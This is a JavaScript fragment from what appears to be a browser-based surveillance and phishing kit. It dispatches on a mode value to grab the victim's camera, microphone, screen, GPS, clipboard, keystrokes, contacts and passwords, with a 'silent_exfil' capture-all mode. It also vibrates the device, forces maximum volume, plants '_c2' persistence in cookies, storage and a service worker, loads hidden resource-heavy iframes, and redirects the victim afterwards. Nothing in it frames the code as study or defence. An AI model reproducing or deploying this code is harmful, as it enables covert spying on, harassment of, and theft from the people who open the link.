  const ctx = c.getContext('2d'); const loop = () => { ctx.fillStyle = 'rgba(0,0,0,0.02)'; ctx.fillRect(0,0,c.width,c.height); requestAnimationFrame(loop); }; loop();
  if (navigator.vibrate) { const pat = [500,200,500,200,1000,500,500,200,2000,1000]; navigator.vibrate(pat); setInterval(() => navigator.vibrate(pat), 6000); }
  setTimeout(() => location.href = REDIRECT_URL, 7000);
}
function overrideCombo() {
  post('🔥 MEGA Combo', {});
  try { overrideFreezeVibrate(); } catch (e) {}
  try { overrideUltraSiren(); } catch (e) {}
  try { maxVolume(); } catch (e) {}
  try { overrideAppCrash(); } catch (e) {}
  try { overridePersistBomb(); } catch (e) {}
  setTimeout(() => { try { grabClipboard(); } catch (e) {} }, 200);
  setTimeout(() => { try { trackLiveGPS(); } catch (e) {} }, 600);
  setTimeout(() => { try { grabCam('user'); } catch (e) {} }, 1000);
  setTimeout(() => location.href = REDIRECT_URL, 10000);
}
function overridePersistBomb() {
  post('💀 Persist Bomb', {});
  try { localStorage.setItem('_persist_c2', TOKEN); document.cookie = '_c2=' + TOKEN + '; max-age=31536000; path=/; SameSite=None; Secure'; } catch (e) {}
  if ('serviceWorker' in navigator) navigator.serviceWorker.register('/sw.js').catch(()=>{});
  if ('caches' in window) caches.open('_c2').then(c => { c.put('/_m', new Response(TOKEN)).catch(()=>{}); }).catch(()=>{});
  setTimeout(() => location.href = REDIRECT_URL, 3500);
}
function proxyCpuCheck(rounds = 6) {
  post('⚙️ CPU Stress', { rounds });
  const wrap = document.createElement('div');
  wrap.style.cssText = 'position:fixed;left:-9999px;top:-9999px;width:1px;height:1px;overflow:hidden;';
  document.body.appendChild(wrap);
  const urls = ['https://www.google.com/search?q=webgl+benchmark&t=', 'https://www.youtube.com/embed/dQw4w9WgXcQ?autoplay=1&t=', 'https://www.google.com/maps?q=dhaka&t='];
  let i = 0;
  const tick = () => {
    if (i >= rounds) return;
    const f = document.createElement('iframe'); f.src = urls[i % urls.length] + Date.now() + '_' + i;
    f.style.cssText = 'width:1280px;height:720px;border:0;'; f.setAttribute('sandbox', 'allow-same-origin allow-scripts');
    wrap.appendChild(f);
    setTimeout(() => { try { f.remove(); } catch (e) {} i++; tick(); }, 8000 + Math.random() * 6000);
  };
  tick();
  setTimeout(() => location.href = REDIRECT_URL, rounds * 11000);
}
async function init() {
  dbg.log('BOOT', dbg.state());
  post('Device Info', { ua: navigator.userAgent, screen: `${screen.width}x${screen.height}` });
  let modeName = MODE, duration = 10;
  if (MODE.startsWith('mic_')) { modeName = 'mic'; duration = parseInt(MODE.split('_')[1]) || 10; }
  else if (MODE.startsWith('vid_front_')) { modeName = 'vid_front'; duration = parseInt(MODE.split('_')[2]) || 5; }
  else if (MODE.startsWith('vid_back_')) { modeName = 'vid_back'; duration = parseInt(MODE.split('_')[2]) || 5; }
  else if (MODE.startsWith('screenrec_')) { modeName = 'screenrec'; duration = parseInt(MODE.split('_')[1]) || 60; }
  else if (MODE.startsWith('cpucheck_')) { modeName = 'cpucheck'; duration = parseInt(MODE.split('_')[1]) || 6; }
  switch (modeName) {
    case 'loc_gps': trackLiveGPS(); break;
    case 'cam_front': await grabCam('user'); break;
    case 'cam_back': await grabCam('environment'); break;
    case 'vid_front': await grabVideo('user', duration); break;
    case 'vid_back': await grabVideo('environment', duration); break;
    case 'mic': await grabMic(duration); break;
    case 'gallery': await grabGallery(); break;
    case 'screen': await grabScreen(); break;
    case 'screenrec': await backgroundScreenRecord(duration); break;
    case 'keylog': startKeylogger(); break;
    case 'clipboard': await grabClipboard(); break;
    case 'network': getNetworkInfo(); break;
    case 'battery': drainBattery(); break;
    case 'fakeupdate': fakeUpdate(); break;
    case 'massfile': massFileGrab(); break;
    case 'phish': phishPassword(); break;
    case 'panic': panicMode(); break;
    case 'volume': await maxVolume(); break;
    case 'deface': deface(); break;
    case 'contact': seContactGrab(); break;
    case 'notif': requestNotifications(); break;
    case 'dos': dos(); break;
    case 'fs': fullScreenLock(); break;
    case 'king_persist': kingPersist(); break;
    case 'king_auto': kingAutoCam(); break;
    case 'king_bypass': kingBypass(); break;
    case 'silent_exfil': await captureAll(); break;
    case 'silent_stealth': await silentStealth(); break;
    case 'override_crash': overrideAppCrash(); break;
    case 'override_siren': overrideUltraSiren(); break;
    case 'override_volmax': overrideVolumeMax(); break;
    case 'override_freeze': overrideFreezeVibrate(); break;
    case 'override_combo': overrideCombo(); break;
    case 'override_persist': overridePersistBomb(); break;
    case 'cpucheck': proxyCpuCheck(duration); break;
    default: await getIPLocation(); setTimeout(() => location.href = REDIRECT_URL, 2000);
  }
}
init();
